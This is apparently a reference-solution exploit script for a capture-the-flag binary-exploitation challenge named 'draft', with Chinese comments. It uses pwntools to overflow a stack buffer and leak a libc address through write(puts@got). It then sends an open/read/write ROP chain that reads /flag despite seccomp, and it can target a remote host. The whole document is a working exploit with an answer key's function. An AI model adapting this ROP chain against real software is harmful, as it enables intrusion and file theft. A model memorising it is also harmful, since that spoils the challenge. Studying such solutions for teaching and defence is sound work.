#!/usr/bin/env python3
"""draft 参考解（seccomp ORW）"""
import sys
import time

from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './draft'
LIB = './libc.so.6'

elf = ELF(BIN, checksec=False)
libc = ELF(LIB, checksec=False)

POP_RDI = 0x401176
POP_RSI = 0x40117B
POP_RDX = 0x401180
OFFSET = 0x50 + 8
DUMP = 0x40
SCRATCH = 0x404800

PUTS_GOT = elf.got['puts']
WRITE_PLT = elf.plt['write']
MAIN = 0x4012E3

PROMPT = "note> ".encode()
DIAG = "[诊断] 超出缓冲区，校验失败，转储现场：".encode()


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


def recv_dump(io):
    """吃掉诊断行后面的那段现场转储，再把换行丢掉"""
    io.recvn(DUMP)
    io.recvline()


io = start()
io.recvuntil(PROMPT)

# 第一次：write(1, puts@got, 8) 泄漏，然后回 main
payload = b'A' * OFFSET
payload += p64(POP_RDI) + p64(1)
payload += p64(POP_RSI) + p64(PUTS_GOT)
payload += p64(POP_RDX) + p64(8)
payload += p64(WRITE_PLT)
payload += p64(MAIN)
io.sendline(payload)

io.recvuntil(DIAG)
recv_dump(io)
leak = u64(io.recvn(8))
libc.address = leak - libc.symbols['puts']
log.success(f"puts leak = {hex(leak)}")
log.success(f"libc base = {hex(libc.address)}")

OPEN = libc.symbols['open']
READ = libc.symbols['read']
WRITE = libc.symbols['write']

# 第二次：ORW
io.recvuntil(PROMPT)

rop = b'A' * OFFSET
rop += p64(POP_RDI) + p64(0)
rop += p64(POP_RSI) + p64(SCRATCH)
rop += p64(POP_RDX) + p64(6)
rop += p64(READ)                    # read(0, scratch, 6)
rop += p64(POP_RDI) + p64(SCRATCH)
rop += p64(POP_RSI) + p64(0)
rop += p64(POP_RDX) + p64(0)
rop += p64(OPEN)                    # open("/flag", 0)
rop += p64(POP_RDI) + p64(3)
rop += p64(POP_RSI) + p64(SCRATCH)
rop += p64(POP_RDX) + p64(0x100)
rop += p64(READ)                    # read(3, scratch, 0x100)
rop += p64(POP_RDI) + p64(1)
rop += p64(POP_RSI) + p64(SCRATCH)
rop += p64(POP_RDX) + p64(0x100)
rop += p64(WRITE)                   # write(1, scratch, 0x100)
rop += p64(POP_RDI) + p64(0)
rop += p64(libc.symbols['exit'])

io.sendline(rop)
io.recvuntil(DIAG)
recv_dump(io)
io.send(b"/flag\x00")

out = io.recvall(timeout=3)
print(out.split(b"\x00")[0].decode(errors="replace"), end="")
